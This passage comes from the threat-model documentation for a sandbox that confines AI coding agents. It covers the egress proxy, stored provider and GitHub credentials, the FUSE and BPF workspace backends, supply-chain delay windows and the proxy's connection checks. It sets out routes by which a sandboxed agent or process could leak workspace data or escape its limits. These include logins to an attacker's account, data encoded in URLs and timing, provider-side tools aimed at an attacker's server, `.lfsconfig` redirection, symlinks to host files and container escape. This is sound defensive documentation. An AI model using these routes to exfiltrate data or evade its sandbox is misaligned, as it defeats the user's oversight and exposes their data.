      `user=` pins one identity (`doc/login-brokering-internals.md`, "Brokered agent logins").
    - A launch that allows several accounts accepts a login to each, so the session's data can reach
      whichever of them the volume is logged in to. The options file's accounts apply
      in every workspace; the option on the command line replaces them for its login.
    - The option applies only to its own launch. Another launch on the volume, from any workspace
      that shares it, can log in to another account. This launch then accepts that login if it
      allows the account too, and otherwise refuses it until the client logs in to an allowed one.
    - A WebSocket that opened before such a login keeps the account that it opened with.
  - An `--accept-any-login` launch accepts one login to any account, so a process can log in to its
    own.
    - The session mounts no workspace, but the volume holds workspace content, such as Claude Code's
      transcripts. So the proxy refuses every write that uses the login until the session has ended
      and the user has confirmed the account.
    - Only the user can tell their own account from an attacker's. If the user answers `y` to an
      attacker's address, the proxy stores that login, and every later launch accepts it. The proxy
      accepts no second login in the launch, even after a revoke of the first, so a process cannot
      replace a login that the user saw succeed. If a process logs in first, the user's own login
      fails.
    - The proxy forwards a read that uses the login, and the read's URL can encode data.
- At inspected hosts, the proxy constrains methods, paths and HTTP framing, but does not validate
  application payloads.
  - An allowed `GET` carries its URL. A path grant narrows the recipient, but the path suffix and
    the query can still encode data.
  - Forwarded headers and allowed request bodies can also carry data.

Inspection therefore does not establish that a request contains no workspace information.

**The web reached through the model provider.**

- Claude Code's WebSearch and Codex's web search run on the provider's servers. The query and its
  results travel inside a model request, and the provider's infrastructure does the searching.
- The proxy sees a request to `api.anthropic.com` or `chatgpt.com`, both inspected. The domains
  searched are in a body, which the proxy never logs. So neither the ruleset nor the audit log
  (`--egress-log`) applies to them. A query is outbound information that the provider relays
  onward.
- Claude Code's WebFetch is the opposite: a direct request from inside the sandbox, through the
  proxy. Only an allowed host answers the request, and the proxy logs it like any other connection.
- A model request can name a server that the provider then connects to: Anthropic's web fetch tool
  and MCP connector, and the `mcp` tool of OpenAI's Responses API. The ruleset never sees that
  connection.
  - Any process in the session can send such a request with the agent's login token, or with the
    placeholder that the proxy replaces, from the persistent volume. The request can name an
    attacker's server and pass workspace data in the call.
  - A refusal of foreign credentials does not stop this: the request carries the session's own
    credential. `doc/TODO.md`, "Server tools that connect where a request says", lists the controls.
  - Web fetch fetches only a URL that already appears in the conversation, and a process that
    writes the request writes the conversation
    (https://platform.claude.com/docs/en/agents-and-tools/tool-use/web-fetch-tool).

Copilot CLI's login stores a forge credential, not merely a model-provider credential.

- `copilot login` obtains an OAuth token with `repo` scope. That scope includes private-repository
  access, subject to the account's permissions and organization restrictions.
- The container has no credential store. So Copilot keeps the token in plaintext under `~/.copilot`
  in the persistent volume, alongside the other agents' provider logins.
- Inside the sandbox, that token:
  - can authenticate private clones from `github.com` and `GET`s on `api.github.com`;
  - cannot, under the default rules, push or modify repositories through `github.com` or
    `api.github.com`;
  - can write through Copilot's four model hosts, `api.githubcopilot.com` and its plan hosts. Each
    is inspected and grants bodyless reads, `POST`, `PUT`, `PATCH` and `DELETE` at its root, and
    the log shows each write by its path.
- Copilot's model hosts also serve two features that write. Copilot provides
  `--disable-builtin-mcps` and `--no-remote-export` to disable them:
  - the GitHub MCP server, which can write files, branches, issues and pull requests with the
    logged-in account. Copilot's own client called its read-only path, `/mcp/readonly`
    (`ko-agent-egress-proxy/doc/preset/github-evidence.md`), but the rules allow every path of the
    host to any process;
  - Copilot's session export to GitHub's web UI.
- The proxy rule `deny preset github` denies every host in the `github` preset,
  including `github.com`, `api.github.com` and the model hosts, unless a later rule grants access
  again.
- Resetting the workspace's agent-state volume discards the stored token ("What the persistent
  volume holds", below).
- GitHub defines the provider-side limits in its [OAuth
  scopes](https://docs.github.com/en/apps/oauth-apps/building-oauth-apps/scopes-for-oauth-apps) and
  [organization access
  restrictions](https://docs.github.com/en/organizations/managing-oauth-access-to-your-organizations-data/about-oauth-app-access-restrictions).

agy's Business login stores a Google Cloud credential for the licensed project.

- Google's default rules have no line for the Business hosts, which a workspace adds as tunnels
  (`defaults/preset/google`). Among them is the Agent Platform API, Vertex AI's API, at
  `aiplatform.googleapis.com` and its `us` and `eu` multi-region hosts. The API manages the
  project's resources as well as serving the project's model endpoints.
- Through such opaque tunnels, the credential can perform whatever operations the user's IAM roles
  allow in the logged-in project. The proxy cannot distinguish those operations from model traffic.
  - Sufficient permissions can permit deploying or deleting model endpoints, starting paid
    training, tuning or batch-prediction jobs, or deploying agent code. Jobs may also require
    permission to use a service account.
  - A job's server-side Cloud Storage access depends on the service identity that performs the
    operation, not just on the logged-in user's bucket access. So a job can read or write storage
    without the sandbox contacting a storage host. Google's [batch-inference
    documentation](https://docs.cloud.google.com/gemini-enterprise-agent-platform/machine-learning/predictions/get-batch-predictions)
    describes those execution identities.
- Storage, Compute and IAM use separate hosts. The sandbox reaches those hosts only where the
  profile or a workspace rule allows them.
- A workspace can add the Business AI Code API's hosts without the three aiplatform hosts. A
  workspace can also use `deny preset google` to deny every host in Google's default rules,
  unless a later rule grants access again.
- Resetting the workspace's agent-state volume discards the stored token ("What the persistent
  volume holds", below).

**Low-bandwidth channels.** The choice of allowed host, request timing and request order can all
encode information. The proxy does not detect or bound these covert channels.

**The workspace.**

- The workspace root is mounted at the path that it has on the host (on Windows, at the path that
  WSL gives it, `/mnt/<drive>/...`). So a path that the agent prints names the same file for the
  user, an IDE and a host build, and none of them translates the path.
- The path itself is therefore visible to the agent in every session, and through the agent's
  prompts to the model provider. The path includes the home directory's name and the layout above
  the workspace root.
- The directory is writable on purpose: the sandbox protects the rest of the host, not the
  workspace.
- With the Git entries listed above protected, an agent can still write data there that your git
  then parses. So a memory-safety bug in git itself remains reachable, exactly as with any cloned
  untrusted repository.
- `.gitattributes` stays writable, but can only invoke filter commands that your host configuration
  already defines.
- One such filter connects outside the egress proxy. Where your host has git-lfs, git-lfs contacts
  the server that `.lfsconfig` names when a host checkout writes an LFS file, and uploads to that
  server at push.
  - The default file rules keep the worktree's `.lfsconfig` read-only. Without a `.lfsconfig` in
    the worktree, git-lfs reads the file from the index, then from `HEAD`, and a session with
    `git-write` writes both.
  - After such a session, in a repository whose worktree has no `.lfsconfig`, read
    `git show :.lfsconfig` and `git show HEAD:.lfsconfig` before a host checkout, merge or pull.
    `git status` can hide the first, because the session can mark the entry skip-worktree.
  - A `.lfsconfig` that includes another workspace file protects nothing unless
    `.ko-agent-sandbox/file/rule` lists that file too. git-lfs reads the file together with its
    includes.
  - git-lfs reads eight keys from `.lfsconfig`, among them `lfs.url`, `lfs.pushurl` and the fetch
    filters. git-lfs ignores every key that names a command (git-lfs 3.7.0,
    `config/git_fetcher.go`, `safeKeys`). The commands that git-lfs runs come from your Git
    configuration and the hooks, which the FUSE backend protects.
  - With `git-write`, the object store, `.git/lfs/`, is writable. A session can place bytes under an
    object's hash that do not have that hash. A host checkout or `git lfs checkout` then writes
    those bytes to the worktree without a download.
    - Those bytes are content that a session could write to the worktree anyway, not a command.
    - The pointer names the true hash. `git lfs fsck` reports the object, git sees the file as
      modified once git reads it, and a server verifying uploads refuses the object at push.
    - A rerere resolution has no such reference, which is why `rr-cache` stays protected.

Everything else writable is output from an untrusted execution environment: build scripts, CI
definitions, IDE configuration that the file rules do not list, generators and binaries. Editing
these files is the agent's job. Confining their author says nothing about what running them on the
host will do. Review the diff first, exactly as for a contribution from a stranger.

That includes a repository the agent created deeper in the tree:

- Neither backend lets a session make a `.git` that git uses, or a *bare layout* (`git init --bare`,
  `git clone --bare|--mirror`, or by hand) outside a `.git`, since a session cannot make a `HEAD`
  there.
- With `git-write`, a session can make a bare layout inside a `.git`, such as in `.git/objects/x/`,
  with its own `config`. Git on the host uses it only for a command run in that directory or below
  it. Both backends refuse to move the directory out into the workspace.
- Where a `writable` line of the workspace's rule file lifts the `HEAD` rule, a session can make a
  bare layout with its own `config` and `hooks/`. Git's ascending discovery adopts it for a host
  command run at or beneath it. Running host git there is running the agent's output.
- `ko-agent-fs/doc/git.md` says which directories git accepts as a repository.

A symlink can expose files outside the workspace, because the reader's filesystem namespace
resolves the symlink's target:

- In the container, a link `x -> /etc/passwd` written in the workspace resolves to the
  *container's* `/etc/passwd`, and a relative `../../..` clamps at the container root. So inside
  the container the link reaches nothing that the sandbox did not already expose.
- On the host the identical link resolves to the host's file, outside the workspace.
- The exposure occurs when a later host process follows the link: a recursive copy configured to
  dereference symlinks, an editor indexing the workspace, or a packaging step.
- A diff shows only the target text, which can make this risk easy to overlook.

The FUSE backend reduces this risk. The FUSE backend refuses absolute targets and targets whose
syntax climbs above the workspace root, including common links into external caches. Two gaps
remain (`fs.rs`, `target_has_portable_syntax`):

- a target containing other symlinks can resolve differently on each side;
- a later `rename` or `link` can move a relative symlink so that its target escapes the workspace.

The creation-time syntax check does not prevent deliberate construction of such links, so such
links still need review. Direct hard links across the workspace mount boundary fail with `EXDEV`,
because the workspace mount and the container root are different filesystems. Hard-linking a
symlink within the workspace can still change where its relative target resolves.

The tree is also shared live with the host:

- Your editor, builds and git run against the same files that the agent is writing. Host and
  sandbox writes race like any two processes on one directory. Only Git's own lock files coordinate
  writes to the writable parts of `.git`.
- On Windows, some host programs cannot write a file that a live session has open, until the session
  closes it. The podman machine's 9p handle imposes Windows sharing rules: PowerShell's
  `Set-Content` fails with "used by another process", while Notepad's save and .NET's `WriteAllText`
  succeed (`ko-agent-fs/fuse/doc/verification-log.md`).
- Concurrent sandbox sessions of one workspace race each other the same way, under the FUSE
  backend too. The sessions share the one FUSE mount: the same files, the same live view, the same
  races.

**The FUSE backend, on the platforms where it is unverified.**

- Under `--workspace=live,fuse`, the workspace reaches the sandbox through `ko-agent-fs-fuse`
  (`ko-agent-fs/fuse/`). That FUSE mount enforces the policy stated under "The host's git executing
  what the sandbox wrote".
- The FUSE backend refuses new `.git` entries and protects the listed Git entries at any depth.
  Read-only bind mounts cannot do so (`doc/design.md`, "Read-only mounts over the protected entries
  are not a backend").
- The FUSE backend can mediate the sandbox's view of the workspace on every host platform, which is
  one reason for FUSE over the alternatives (`ko-agent-fs/fuse/doc/architecture.md`, "Mediation
  mechanism").

The launch-time guard has these scope limits (`ko-agent-fs/policy/doc/git-metadata.md`, "Relocated
hook directories" and "Nested and bare repositories"):

- The targets of symlinks at or inside listed entries deeper than the root's entries remain
  writable.
- On a host without git, and for a repository elsewhere on the host that names a hook directory in
  the workspace, hooks can stay writable ("The host's git executing what the sandbox wrote", above).
- The check is a snapshot. A repository that the host makes or changes during a session is protected
  by its `.git` name and by the `HEAD` rule, but not checked until the next launch. Under the FUSE
  backend, a launch that joins the mount of a running session has that session's check. Until then:
  - hooks that it keeps in its worktree stay writable;
  - so do the `config` and `hooks/` of a new bare repository.

  The resolution chains that the check accepts consist of components that the sandbox cannot
  write or rename, except the directories above a nested repository's worktree, whose `.git` moves
  with them. So the sandbox cannot redirect those chains itself.

What an auditor trusts, and how each link is checked:

- **The source.** No binary is shipped. The Rust source travels inside the launcher jar, readable in
  this repository, and `--build` compiles it in a pinned `rust:slim` container on the user's own
  host.
- **The dependency tree**, pinned by `Cargo.lock` (`--locked` at every cargo step). `--self-test`
  checks the tree with a pinned `cargo-deny`, permissive licenses only, while it builds its image.
  - `--build` does not run the check. The workspace's manifests, `Cargo.lock` and the policy file,
    `container/ko-agent-self-test/deny.toml`, determine its result, so a user's run would repeat the
    developer's.
- **The installed binaries' source version.** The launcher digests the bundled source, passes the
  digest into the image build, and checks each installed binary's `--version` against the digest.
  A mismatch fails `--build`.
  - This check detects a mismatched installation. A binary reports the value itself, so the check
    does not independently attest the binary's contents or the build toolchain.
- **The FUSE backend's daemon serves without privileges.** The daemon runs as your user, never as
  the root of the podman machine or the host. It mounts with the capabilities of rootless podman's
  user namespace, and drops them before it serves a session's first request
  (`ko-agent-fs/fuse/doc/architecture.md`, "Where the mount is made", says what that limits).
  - The daemon is installed in the podman machine user's home on macOS and Windows, or in the host
    user's home on native Linux (the README names the path).

What is measured, each item through the whole production stack
(`ko-agent-fs/fuse/doc/verification-log.md` has the runs):

- the name rule, on macOS against both APFS variants and on Windows against a real NTFS volume;
- coherency, on macOS and Windows for `read()` and an established `mmap`, with the share-lock cost
  on Windows that "The workspace" notes.

The rest is not measured, which is what the README's status, Beta, means. On Linux the guarantees
are derived by reasoning. The FUSE backend still enforces every `--workspace=live,fuse` session, on
every platform.

A version mismatch, a failed self-test or a failed mount aborts the launch. None of them falls back
to a plain bind mount.

`ko-agent-fs/fuse/doc/`, `ko-agent-fs/policy/doc/` and `ko-agent-fs/doc/testing.md` hold the
implementation, the policy derivation and the test evidence. `ko-agent-fs/doc/git.md` describes
how git finds a repository.

**The BPF backend.** `--workspace=live,bpf` mounts the workspace directory itself, writable. BPF
programs of type `BPF_LSM_CGROUP` enforce the workspace policy's rules. The programs attach to the
session's own cgroup in the podman machine, so the host and every other container keep unrestricted
access to the same files.

- `doc/bpf-lsm-cgroup.md` states what the backend promises and what the backend changes ("What is
  gained and what is lost").
- `ko-agent-fs/bpf/doc/architecture.md` says how the backend keeps those promises.
- `ko-agent-fs/bpf/doc/evidence.md` says what the suites measured.
- The backend runs only on the podman machines of macOS and Windows. Native Linux needs
  `--workspace=<mode>,fuse` (`doc/TODO.md`, "The BPF backend's later versions").

What an auditor trusts, and how each link is checked:

- **The program.** The program is C, `ko-agent-fs/bpf/policy.bpf.c`. `--build` compiles it in the
  podman machine against that machine's own kernel.
  - At load, the kernel's verifier refuses any read or write outside the bounds that the verifier
    proves. So a C memory error fails the launch, and a program with one never runs.
  - The classifier is compiled a second time for the host and run through the workspace policy's
    corpus (`ko-agent-fs/policy/tests/bpf_equivalence.rs`). There the two classifiers decide alike,
    apart from the rules that the BPF backend adds (`doc/bpf-lsm-cgroup.md`, "Directories").
  - `--self-test` performs the policy suite's corpus of operations under the installed program on
    the podman machine's kernel, and compares each answer with the expected one
    (`src/main/scala/BpfSelfTest.scala`). So a kernel that the evidence did not measure is tested
    where it runs.
- **The controller is privileged and parses nothing of the workspace.** The controller runs under
  the podman machine's `sudo -n`, several times per session: to remove what ended sessions left, to
  attach the policy, to verify a program set for the next launch, and to remove the session's pins
  at its end. `--build` and `--self-test` run it too. The session has no path to the controller.
  The controller:
  - loads the BPF object from its own directory;
  - fills the maps from records that an unprivileged program wrote: the guard at a launch
    (`ko-agent-fs --resolve --bpf-records`), `fixture records` for `--self-test`'s corpus. It also
    fills them from the identities that the controller reads for itself;
  - attaches only below the invoking user's slice, and pins the links: it stores each in the BPF
    filesystem, which keeps the links in force after the controller exits;
  - exits before the container exists, in the run that attaches the policy. The run that verifies
    the next launch's program set goes on in the background and can overlap the session.
- **No container process runs before the policy is proven.**
  - A read-back, a second program, runs with the controller's privileges and lists what the kernel
    attached.
    - It compares the hook set, each program's tag and the read-only data with the installed
      object's. It compares the shape of each of the program's maps with the expected one, and the
      contents of the four maps that hold the records with the launch's records. It does not compare
      the contents of the working maps.
    - Both programs derive the expected policy from the records with the same function
      (`ko-agent-fs/bpf/backend.h`, `expect_policy`). So the read-back cannot find a defect in that
      function. The fixture's refused operations, below, test the enforcement itself.
  - The four maps that hold the records are frozen against writes from user space.
  - Then the launcher's own process, below the attach cgroup, runs one refused operation per hook
    and one write per rule line against a fixture under the state root. The fixture runs on the
    first launch after a boot, after `--build`, after a change of the rules or the hook settings,
    and after a failed run; a later launch does only the read-back
    ([architecture.md](ko-agent-fs/bpf/doc/architecture.md#lifecycle), step 3, says what that leaves
    undetected).
  - A difference ends the launch with nothing bound writable.
  - The container then starts only once the podman machine has read the cgroup of the container's
    initialized process, below the attach cgroup.
- **The policy outlives the controller and cannot lapse without root.** A pinned link detaches only
  when its cgroup is removed, and a cgroup that holds the container cannot be removed. A read-only
  session (`--workspace=read-only,bpf`) gets a policy that records no workspace root, only the
  volume's. So a descriptor that a live session passes to the read-only session opens nothing on
  the share for writing.
- **Two backends never share a tree.** Every sandbox container carries labels that name its
  settings, its volume and the identity of each directory that it mounts from the host. Under one
  launch lock per podman machine, a launch is refused beside a live session of the other backend or
  socket setting:
  - when that session shares the volume or a mount;
  - when that session's recorded path no longer names its directory.

  Three further cases:
  - A container of an older launcher has no labels. Such a container ran the FUSE backend with no
    socket setting. So a `bpf` or `unix-socket` launch is refused beside that container, and a FUSE
    backend launch is not.
  - A read-only launch that the probe leaves without a policy counts as a FUSE backend session too.
  - The later launch makes this check. An older launcher does not, so it also starts beside a `bpf`
    or `unix-socket` session.
- **The installation and the program set verified ahead.** `--build` installs the binaries at
  `~/.local/share/ko-agent-sandbox/bpf/` in the podman machine ([uninstall.md](doc/uninstall.md)
  says how to remove them).
  - `--build` records the installed object's tags under the running kernel.
  - `--build` keeps one program set loaded and verified ahead of the next launch. That launch takes
    the program set by renaming the set's pin directory, after the read-back checked the set.
  - A `live,bpf` launch refuses an installation whose source id is not its own bundle's, as the FUSE
    backend's `--version` is checked.
  - A `live,bpf` launch also refuses an installation whose tags were recorded under another kernel
    than the one the machine runs, as after `podman machine os upgrade` or `wsl --update`.
  - Either refusal says to run `--build`. A `read-only,bpf` launch is not refused in these cases: it
    runs without a policy, under only podman's `ro` bind, and prints a note.
- **Refused attribute routes that the hooks do not cover, and FIFOs.**
  - The seccomp profile refuses xattrs, ACLs and file flags ("The default's seccomp profile",
    below).
  - The podman machines' shares answer `ENOTTY` to the filesystem ioctls that change a file through
    a read-only descriptor. The every-hook suite measured that answer on both podman machines.
  - The first version does not refuse those ioctls with seccomp. `doc/TODO.md` says what reopens
    that decision ("Attribute routes as `--workspace` values, spending the free hook slots").
  - A FIFO on the share is refused by type: its creation, its opening, a change of its times, and
    under `unix-socket` its receipt (`doc/limitations.md`, "No FIFO in the workspace").

What is measured: the sections "One hook on macOS" to "Launcher on WSL podman" of
`ko-agent-fs/bpf/doc/evidence.md`, including the launcher's own rows. Each section of the policy,
lifecycle, benchmark and launcher suites binds its figures to the digest of its sources' code.
`bpf` is the default of both modes (`doc/bpf-lsm-cgroup.md`, "Launches").

**What is inside TLS, for the hosts that stay opaque.**

- A `tunnel` host is deliberately not inspected. So the proxy sees only the handshake, and cannot
  tell a `GET` from a `POST`.
- The defaults hold no `tunnel` host. A host stays opaque only through a workspace's own `tunnel`
  line, such as agy's `/voice` host, where inspection fails the client's HTTP/2
  (`doc/agent-measurement.md`, "Measurement").
- An inspected model host, such as `api.anthropic.com`, `chatgpt.com`, `api.openai.com`, agy's two
  `cloudcode-pa.googleapis.com` hosts, Kiro's `runtime` and `management` hosts and Copilot's four
  hosts in the defaults, grants bodyless reads and the four write methods at its root.
  The proxy holds each request's conversation and provider token in memory, in plaintext, whether
  or not the launch selects a credential.
- An inspected login host, such as `auth.openai.com`, `platform.claude.com`,
  `oauth2.googleapis.com` and Kiro's `prod.us-east-1.auth.desktop.kiro.dev`, puts the login's
  codes and tokens in the proxy's memory in plaintext, refresh tokens included.
  `oauth2.googleapis.com` serves every Google client's token exchange, not only agy's.
- Inspection lets the retained log record each request's method and target. An opaque tunnel logs
  only the `CONNECT`.
- Every other defaults host is inspected, including the bulk package registries, at a known
  per-request handshake cost. Security is not traded for performance (`doc/design.md`, "Design
  principles to preserve").

**What the persistent volume holds.**

- Every session mounts every installed agent's state read-write under the same uid, regardless of
  which agent the host launched.
- The launched command is not a security principal. Any process in the sandbox can use another
  agent's provider login, and can read that agent's history, session metadata and, unless the proxy
  brokers the login, its real tokens. Any process can also change another
  agent's configuration and MCP definitions for a later session.
- This sharing is deliberate. An agent can invoke another installed agent as a command or MCP
  server, and the called agent reuses its persisted login and configuration. The workspace, not the
  agent executable, is the isolation boundary.
- Later sessions read the volume as trusted input. Some stored state, especially MCP server
  definitions, names commands to execute.
  - `--reset` removes the workspace's default agent-state volume, unless `--persistent-volume` is in
    force for it. Use it if that state is suspect.
  - Nothing signals when the state is suspect. `doc/plan-executable-agent-configuration.md` plans
    two phases that close that gap.
- The sandbox mounts the volume's `home` at `~/persistent-volume`. Of a session's two containers,
  only the egress proxy mounts the volume's `store`, which keeps the placeholder of each preset
  credential that a launch on the volume selected, and each brokered login's real tokens
  (`doc/design.md`, "The persistent volume's store"; `doc/login-brokering-internals.md`, "Brokered
  agent logins").
  - Every launch on the volume shares its logins, including those of agents that it never runs.
    `--reset` removes the store with the volume; `--reset-login=<login>` drops one login, and
    `--reset-login=all` every login, including on a volume named by `--persistent-volume`, on its
    command line or in the options file, which `--reset` preserves.
  - A session of a launcher from before this layout mounts the volume's root, store included. A
    launch refuses while such a container uses the volume, and the root's mode `0555` ends such a
    session at its entrypoint.
- `--persistent-volume` lets workspaces share a named volume. State written by one workspace becomes
  input to every other workspace that uses that volume.
  - Each launch with the option says so, and names the options file when the option came from
    there.
  - `--reset` deliberately preserves this explicitly shared volume, whether its command line or the
    options file names the volume. So `--reset` does not remove credentials or suspect state stored
    there.
- A launch from a Git linked worktree may share the main worktree's volume, if you agree at the
  launch's prompt. The linked worktree's own `.git` metadata names the main worktree, and the
  launch shows the main worktree before asking.
  - State that a session in either worktree writes is input to every later session of both
    worktrees. That state includes provider credentials, history, configuration and MCP definitions.
  - `--reset` in the linked worktree removes only that worktree's own volume, and names the main
    worktree's volume, which it leaves in place.
  - `--reset` in the main worktree removes the shared volume and logs out every worktree that shares
    it. While a linked worktree's session still mounts the volume, podman refuses the removal, and
    the reset reports that failed step. Run the reset again after that session ends.
  - When the launch shows no prompt (`--session-start=immediate`, or no terminal), the launcher
    mounts the worktree's own volume and says so.
- Removing a stored credential does not revoke copies already held elsewhere. Revocation remains the
  provider's operation.
- Concurrent sessions of a workspace mount the volume read-write. Writes to the same state file can
  overwrite earlier changes or leave inconsistent content.
- A `--reset` from another terminal deliberately ends live sessions. If the reset races with a
  launch, that launch fails rather than continue with weaker confinement.

**A repository that ships wide egress rules.** Review `.ko-agent-sandbox/egress/rule` before
launching in an unfamiliar workspace, as you would its build scripts.

- A `tunnel` line allows opaque traffic to its host, and a `method=` line can grant writes at its
  path.
- The sandbox enforces those grants. The sandbox does not establish that the workspace's choices are
  appropriate.

**The supply chain.**

- Base images, the JDK, and whatever `cs`, `uvx` or `npx` fetches at the agent's request are
  trusted as they arrive.
- When npm resolves a version from the registry, npm refuses a version published in the last three
  days, even an exact pin (`min-release-age` in npm's builtin config file, which
  `container/ko-agent-sandbox/Containerfile` writes).
  - The window exists because an agent chooses to run `npx`.
  - The window does not affect a locked install. `npm ci`, and an argument-free `npm install` with
    an up-to-date lockfile, install the lockfile's resolved versions without resolving, young
    versions included. So a lockfile written outside the sandbox brings in what it names.
  - A project's `.npmrc` can shorten the window by setting `min-release-age`. `npm install -g` does
    not read that file, so a global install shortens the window on the command line.
- When Cargo resolves a dependency from crates.io, Cargo refuses a version published in the last
  three days, even an exact pin (`registry.global-min-publish-age` in `/.cargo/config.toml`, which
  `container/ko-agent-sandbox/Containerfile` writes).
  - The window exists because an agent chooses which crates to add to a project.
  - `cargo install <crate>` ignores the window, for the crate and for its dependencies, and Cargo
    1.101.0 has no setting that changes this. So an agent can still install a crate published an
    hour ago.
  - A version that `Cargo.lock` already names is used, young or not. So a lockfile written outside
    the sandbox brings in what it names, until `cargo update` in a session downgrades a version
    that is too young.
  - `Cargo.lock` does not record the window, so `--locked` accepts a lock written on the host in a
    session, and a lock written in a session on the host.
  - A project's `.cargo/config.toml` can shorten the window by setting
    `registry.global-min-publish-age`, and `CARGO_RESOLVER_INCOMPATIBLE_PUBLISH_AGE=allow` turns it
    off for one command.
  - A toolchain older than Rust 1.100, which a project's `rust-toolchain.toml` can pin, ignores the
    window. Rust 1.98.1 prints a warning that says so.
- Both windows are three days, following Dependabot's default cooldown. Dependabot's reason is that
  most compromised releases are caught within hours or days
  (https://github.com/dependabot/dependabot-core/discussions/15582).
  - Dependabot exempts security updates from its cooldown. These windows hold back security fixes
    too.
  - A longer window would also stop a compromise that takes longer to notice. But it would hold back
    fixes for as long, and make `cargo update` downgrade more of the versions locked on the host.
- The image sets no such window for uv. uv records `exclude-newer` in `uv.lock`, so an image-level
  window would make a lock written on the host fail `uv sync --locked` in a session, and a lock
  written in a session fail it on the host. A project that wants the window sets `exclude-newer`
  under `[tool.uv]`, and the project's lock then records the setting for every machine.
- npm's install-time audit is off by default (`doc/egress-rule-example/npm-audit/rule`, the audit
  line; "Reading without being able to write", below). Where a project enables the audit, its
  warnings do not stop installation.

**Container, runtime and kernel escape.** The boundary ultimately depends on rootless podman, the
OCI runtime, namespaces, seccomp and the kernel that runs the containers: the host's on Linux, the
podman machine's elsewhere.

- This design is not built to contain a working kernel or container-runtime exploit. If such an
  exploit enters the threat model, the answer is a stronger isolation layer (gVisor, a microVM), at
  its compatibility cost, not more flags here.
- The `--nesting=none` seccomp profile ("No containers inside the sandbox by default") is not such
  containment. The profile removes kernel interfaces from a session's reach: those that a user
  namespace unlocks, the mount syscalls, `io_uring`, and the syscalls that change extended
  attributes, ACLs and file flags. The profile claims nothing about an exploit already
  running.
- The podman machine on macOS and Windows is not that layer either. A process that escapes the
  container into the podman machine reaches every host directory that the machine shares:
  `/Users`, `/private` and `/var/folders` on macOS, and the `C:` drive at `/mnt/c` on Windows
  (`ko-agent-fs/fuse/doc/verification-log.md` records these observed mounts).
- On macOS the podman machine's user also runs `sudo` without a password (Fedora CoreOS
  44.20260817.3.1, over `podman machine ssh`, 2026-09-22).

**Resource exhaustion.**

- The PID limit and the memory limit bound runaway process and memory use. The sandbox runs without
  a memory limit, with a warning, where podman reports no memory total and `--memory` is not given.
- CPU, disk growth in the workspace, network bandwidth, and denial of service against the host in
  general are not comprehensively bounded.

## Egress proxy

- The HTTP proxy runs in a separate container that the agent cannot modify.
- The sandbox's internal network has no route to external destinations, so outbound HTTPS
  connections must pass through the proxy.
- The proxy's container is created for each run and removed afterward. The container uses the
  reserved names described under "Silent changes to what you own".
- The audit log is appended through a bind mount of one file, in the run's directory under the
  launcher's host state. The log survives container removal.
- Every line is written to that file and to the proxy's stderr, a copy that podman removes with the
  container.
  - After the first failed write to the file, as on a full disk or a file made read-only, the proxy
    serves no new connection for the rest of the run, even if later writes succeed. A log that
    resumed would lack the lines between, and nothing in the log would say so.
  - A failed write to the stderr copy has no effect.
  - A host-command proxy has no second copy. That proxy's stderr is its log, a file in the run's
    directory ([doc/run-on-host-internals.md](doc/run-on-host-internals.md)). A failed write to that
    log has the same effect as a failed write to the file.
  - A proxy that cannot write a startup line before its ready line exits, and accepts no connection.
  - A host-command proxy is not started when its log cannot be created in the run's log directory,
    and its command is refused with the reason (`RunOnHostProxy.keepAuditLog`). A log only in the
    command's own directory would be deleted with that directory.
  - Every later request, a `CONNECT` or not, receives `403` with the reason
    `audit log cannot be written: <the I/O error>`. The reason is in the response body, which
    `ko-sandbox-egress-check` prints, and in the `Proxy-Status` field, which the host-command
    supervisor reads. The proxy stays up to give that answer, because podman removes an exited
    `--rm` container with its output, the reason included.
  - A connection whose `allow` line was written before the failure continues to its end. The proxy
    writes that line before the first relayed byte, and an inspected connection carries one
    request. Its later `error`, `chunked-end` or `websocket-end` line may be missing from the file.
  - The `deny` lines of the refused requests are still written to stderr, and to the file if the
    file accepts them again.

Each connection passes these checks and transitions in order:

1. `CONNECT` only: any other method gets a `400`
1. port 443 only
1. IP-literal targets are refused, not just dotted quads. The resolver also accepts `127.1` and
   `2130706433` as spellings of `127.0.0.1`, and a match on the first form alone is a known bypass
   class
1. the resolved ruleset allows the hostname, by an exact entry in its host map. The map already
   incorporates rule order, including grants that follow denials
1. DNS is resolved once to obtain the candidate addresses
1. every address that the name resolved to must be public. A name that answers with a loopback,
   RFC1918, link-local or CGNAT address is refused outright. The connection uses those validated
   addresses without a second lookup
1. `200 Connection Established` accepts the `CONNECT`. This response is the last plaintext HTTP
   response on the client connection, and the client must then begin TLS
1. the client's TLS ClientHello is parsed within a fixed byte budget
1. Encrypted ClientHello is refused on an opaque tunnel: a `tunnel` host, or any host of a proxy
   image that runs on its own, with inspection off. There the origin receives the client's hello,
   and the extension would hide the name that actually selects a backend
   - GREASE ECH is refused there too, since it is indistinguishable by design. It is the dummy
     extension that a client without an ECH configuration can send, as browsers do by default
     (RFC 9849, 6.2). A client that sends it fails on every `tunnel` host. agy 1.5.30 sent it
     when measured, and the sandbox image turns it off in Go programs with
     `GODEBUG=tlsechgrease=0`
   - On an inspected host the proxy answers the hello itself and ignores the extension, as a
     server without ECH does. The origin receives the proxy's own hello, so the extension selects
     no backend. A GREASE client continues, and a client with a real ECH configuration ends the
     handshake before it sends application data (RFC 9849, 6.1.6)
1. SNI must be present, and must equal the hostname in the `CONNECT`.
   - This step also keeps a destination named by address out of both treatments. SNI carries no
     address, so a client connecting to an address sends no SNI, and this step refuses the hello.
   - A leaf can name an address (an `iPAddress` subject alternative name). So the protocol would let
     the proxy inspect such a destination, but this design does not
1. only then does the connection become a tunnel: inspected for an inspected host, opaque for a
   `tunnel` host

Steps 8-11 prevent `CONNECT allowed.example:443` from carrying a TLS handshake for another name at
the same address. These checks follow the `200`, so a failure closes the connection. Before the
`200`:

- malformed or non-CONNECT requests receive `400`;
- policy refusals receive `403` with the reason and suggested next step;
- DNS or connection failures receive `502`;
- an internal failure receives `500`;
- a connection past the limit of 256 at once receives `503`. The proxy writes no audit line for it.

Each of these responses also carries the reason in an RFC 9209 `Proxy-Status` field, and so does
each response that the proxy generates inside an inspected connection
([doc/design.md](doc/design.md#proxy-status-on-the-proxys-own-responses)).

Clients often hide failed-CONNECT response bodies, so the sandbox image provides
`ko-sandbox-egress-check <host>` to read them ([README.md](README.md#reference), `--egress-check`).

With `HTTPS_PROXY` set where the launcher runs, step 6 connects through the upstream proxy, with a
`CONNECT` that names the validated numeric address (`doc/egress-proxy.md`, "Through an upstream
proxy"):

- The local checks still decide what is allowed, and the upstream proxy does not resolve the origin
  hostname. Steps 8 to 11 are the same in the returned tunnel. The upstream proxy cannot override a
  local refusal.
- An upstream refusal or connection failure produces `502`, with no direct-connect fallback.
